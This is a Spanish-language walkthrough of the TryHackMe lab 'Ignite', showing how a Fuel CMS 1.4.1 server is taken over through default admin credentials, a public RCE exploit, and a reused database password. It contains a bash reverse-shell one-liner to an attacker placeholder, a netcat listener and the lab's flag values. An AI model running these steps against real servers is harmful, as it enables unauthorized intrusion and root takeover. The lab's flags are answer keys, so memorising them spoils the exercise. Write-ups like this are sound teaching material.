---
layout: writeup
title: Ignite - TryHackMe
excerpt: "Para resolver Ignite se realizó un reconocimiento inicial identificando un servicio HTTP. Durante la enumeración se descubrió un CMS Fuel accesible junto con credenciales por defecto que permitieron acceso al panel administrativo. Finalmente, se explotó una vulnerabilidad RCE en Fuel CMS para obtener una reverse shell y se escalaron privilegios mediante reutilización de credenciales encontradas en archivos de configuración."
date: 2026-04-17
classes: wide
header:
  teaser: /assets/images/thm-writeup-ignite/ignite_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - Linux
  - Fuel CMS
  - RCE
  - Reverse Shell
  - Default Credentials
  - Credential Reuse
---

![Logo Máquina Ignite](/assets/images/thm-writeup-ignite/ignite_logo.png)

Para resolver Ignite se realizó un reconocimiento inicial identificando un servicio HTTP. Durante la enumeración se descubrió un ***CMS Fuel*** accesible junto con credenciales por defecto que permitieron acceso al panel administrativo. Finalmente, se explotó una vulnerabilidad RCE en Fuel CMS para obtener una reverse shell y se escalaron privilegios mediante reutilización de credenciales encontradas en archivos de configuración.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sVC --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap](/assets/images/thm-writeup-ignite/scanPorts.png)

Como podemos ver, nos ha reportado un solo puerto abierto: el puerto 80 servidor ***Apache***.

## Enumeración

Una vez hemos comprobado qué puerto está abierto y que se está ejecutando en él, vamos a indagar más.

Accederemos al puerto 80 servidor Apache mediante el navegador. Nos muestra una página web que indica que se está utilizando el CMS ***Fuel 1.4***.

```
http://<IP victima>/
```

![Acceso servidor Apache](/assets/images/thm-writeup-ignite/accesoServerApache.png)

Analizando más en detalle, descubrimos más información en el archivo `robots.txt`, se trata de un directorio llamado `/fuel/`.

```
http://<IP victima>/robots.txt
```

![Archivo Robots servidor Apache](/assets/images/thm-writeup-ignite/archivoRobotsServerApache.png)

Si accedemos a dicho directorio, podemos ver el panel de login del CMS Fuel.

```
http://<IP victima>/fuel/
```

![Directorio Fuel servidor Apache](/assets/images/thm-writeup-ignite/directorioFuelServerApache.png)

## Explotación

Teniendo todos los datos que hemos enumerado en la fase anterior, vamos a intentar obtener acceso al panel administrativo del CMS.

Investigando, encontramos unas credenciales por defecto para dicho CMS Fuel, se tratan de las credenciales `admin:admin`. Con ella podemos acceder al panel de administración correctamente.

![Credenciales por defecto Fuel](/assets/images/thm-writeup-ignite/credencialesPorDefectoFuel.png)

Como podemos ver, tenemos acceso a dicho panel de administración. Se trata exactamente del ***CMS Fuel 1.4.1***, esto nos ayuda para más tarde investigar las vulnerabilidades sobre esta versión.

```
http://<IP victima>/fuel/dashboard
```

![Panel Administración Fuel](/assets/images/thm-writeup-ignite/panelAdministracionFuel.png)

Para esta versión, existe un exploit RCE que nos permitirá ejecutar una web shell en el servidor Apache.

```bash
searchsploit Fuel 1.4
```

![Searchsploit RCE Fuel](/assets/images/thm-writeup-ignite/searchsploitRCEFuel.png)

Vamos a utilizar este exploit para entablarnos una reverse shell. Primero, nos copiamos el script de python.

```bash
cp /usr/share/exploitdb/exploits/php/webapps/50477.py .
```

![Copiar Script Python](/assets/images/thm-writeup-ignite/copiarScriptPython.png)

Luego, ejecutamos dicho script y ejecutamos dicha web shell.

```bash
python3 50477.py -u http://<IP victima>
```

![Web Shell](/assets/images/thm-writeup-ignite/webShell.png)

Antes, debemos con la herramienta `netcat`, ponernos en escucha por el puerto 4444 para entablar dicha reverse shell.

```bash
rlwrap nc -lvnp 4444
```

![Netcat Escucha](/assets/images/thm-writeup-startup/netcatEscucha.png)

Nos entablamos dicha reverse shell con el siguiente payload hacia nuestra máquina atacante. Y una vez que tenemos la reverse shell, hacemos que dicha shell sea completamente interactiva.

```bash
bash -c "bash -i >& /dev/tcp/<IP atacante>/4444 0>&1"

python3 -c "import pty; pty.spawn('/bin/bash')"
```

![Reverse Shell 1](/assets/images/thm-writeup-ignite/reverseShell1.png)

![Reverse Shell 2](/assets/images/thm-writeup-ignite/reverseShell2.png)

Por último, podemos obtener la flag del usuario (`6470e394cbf6dab6a91682cc8585059b`) que se encuentra en el directorio personal del usuario `www-data`.

```bash
cat /home/www-data/flag.txt
```

![Flag User](/assets/images/thm-writeup-ignite/flagUser.png)

## Post-explotación

Ahora que tenemos acceso a la máquina víctima, solo debemos de elevar privilegios hacia el usuario `root`. 

Si analizamos la máquina, podemos encontrar un archivo llamado `database.php` ubicado en los directorios del CMS Fuel. Contiene credenciales del usuario `root` para acceder a la base de datos, pero puede ser que haya reutilización de contraseñas.

```bash
cat /var/www/html/fuel/application/config/database.php
```

![Archivo Database](/assets/images/thm-writeup-ignite/archivoDatabase.png)

Si intentamos utilizar dicha contraseña (`mememe`), podemos ver que accedemos correctamente al usuario `root`.

```bash
su root
```

![Shell Root](/assets/images/thm-writeup-ignite/shellRoot.png)

Por último, podemos obtener la flag de root (`b9bbcb33e11b80be759c4e844862482d`) del archivo `root.txt` en su directorio personal.

```bash
cat /root/root.txt
```

![Flag Root](/assets/images/thm-writeup-ignite/flagRoot.png)

## Conclusión

En esta máquina se observa una mala configuración en un CMS que permite el uso de credenciales por defecto, facilitando el acceso al panel administrativo. A partir de ahí, se explota una vulnerabilidad de ejecución remota de código para obtener acceso al sistema. Finalmente, la escalada de privilegios se logra mediante reutilización de credenciales encontradas en archivos de configuración, permitiendo el acceso como `root`.